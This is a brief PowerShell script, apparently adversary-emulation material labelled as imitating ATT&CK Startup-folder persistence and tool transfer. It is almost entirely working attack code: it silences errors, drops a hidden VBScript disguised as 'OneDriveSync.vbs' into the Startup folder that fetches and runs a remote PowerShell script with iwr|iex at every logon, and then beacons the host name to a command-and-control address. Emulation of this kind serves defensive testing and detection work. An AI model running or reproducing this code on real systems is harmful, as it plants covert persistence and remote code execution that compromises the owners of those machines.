# imitation of T1547.001 (Startup folder) + T1105 (ingress tool transfer): drops a hidden VBScript into the Startup
# folder that would launch a hidden PowerShell download at every logon, then beacons
$ErrorActionPreference = 'SilentlyContinue'
$vbs = Join-Path ([Environment]::GetFolderPath('Startup')) 'OneDriveSync.vbs'
$cmd = 'powershell -nop -w hidden -c "iwr http://cdn.example-loader.net/u.ps1 -UseBasicParsing | iex"'
Set-Content -Path $vbs -Value ('CreateObject("WScript.Shell").Run "' + $cmd.Replace('"', '""') + '", 0')
(Get-Item $vbs).Attributes = 'Hidden'
Invoke-WebRequest -UseBasicParsing -Uri "http://c2.example-ops.net/hi?h=$env:COMPUTERNAME" | Out-Null
